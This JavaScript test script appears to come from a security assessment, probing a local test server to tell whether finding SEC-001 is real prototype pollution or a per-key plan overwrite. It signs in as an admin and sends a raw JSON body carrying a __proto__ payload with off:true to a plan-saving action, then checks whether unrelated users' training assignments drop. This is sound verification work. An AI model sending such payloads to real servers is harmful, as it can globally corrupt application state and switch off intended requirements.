/* sec001-focus.mjs — disambiguate SEC-001: real prototype pollution vs a plan clobber.
 * Read-only intent against the LOCAL rig only. */
const SITE = process.env.SITE || "http://127.0.0.1:8888";
function jar() {
  let c = "";
  return {
    async call(action, payload = {}) {
      const r = await fetch(`${SITE}/api`, { method: "POST", headers: { "Content-Type": "text/plain;charset=utf-8", ...(c ? { cookie: c } : {}) }, body: JSON.stringify({ action, ...payload }) });
      const sc = r.headers.get("set-cookie") || ""; const m = /bsi_sess=([^;]*)/.exec(sc); if (m) c = `bsi_sess=${m[1]}`;
      let b; try { b = await r.json(); } catch { b = { ok: false, error: "<non-json>" }; }
      return { status: r.status, ...b };
    },
    async raw(bodyString) {
      const r = await fetch(`${SITE}/api`, { method: "POST", headers: { "Content-Type": "text/plain;charset=utf-8", ...(c ? { cookie: c } : {}) }, body: bodyString });
      const sc = r.headers.get("set-cookie") || ""; const m = /bsi_sess=([^;]*)/.exec(sc); if (m) c = `bsi_sess=${m[1]}`;
      let b; try { b = await r.json(); } catch { b = { ok: false, error: "<non-json>" }; }
      return { status: r.status, ...b };
    },
  };
}
async function signIn(s, u, p) { const r = await s.call("login", { username: u, password: p, geo: { country: "US" } }); if (r.ok) { const st = await s.call("noticeState", {}); if (st.outstanding) await s.call("acceptNotice", {}); } return r; }
const s = jar();
await signIn(s, "director@wisc.edu", "local-demo-1");

const n = async (u) => ((await s.call("trainingPlan", { username: u })).assigned || []).length;

// State right now (a FRESH process from this script's point of view — but the rig server is warm).
console.log("member assigned NOW (fresh session, before I send anything):", await n("member@wisc.edu"));
console.log("peerb  assigned NOW (never targeted by __proto__ payload)   :", await n("peerb@wisc.edu"));

// Control 1: a NON-__proto__ bogus requirement key with off:true — per-key merge, must NOT touch a member's real reqs.
await s.call("adminSaveTrainingPlan", { plan: { "zzz-not-a-real-req": { off: true } } });
console.log("member after bogus non-proto key {off:true}:", await n("member@wisc.edu"), "(clobber hypothesis would leave this unchanged from a clean baseline)");

// Control 2: raw __proto__ but with a DISTINCTIVE marker field (note), then see if unrelated resolution is globally affected.
const raw = '{"action":"adminSaveTrainingPlan","plan":{"__proto__":{"off":true}}}';
const r = await s.raw(raw);
console.log("raw __proto__ save ok:", r.ok);
console.log("member after raw __proto__ {off:true}:", await n("member@wisc.edu"));
console.log("peerb  after raw __proto__ {off:true}:", await n("peerb@wisc.edu"), "(if peerb ALSO drops to 0, that is GLOBAL Object.prototype.off — pollution, not a per-key clobber)");
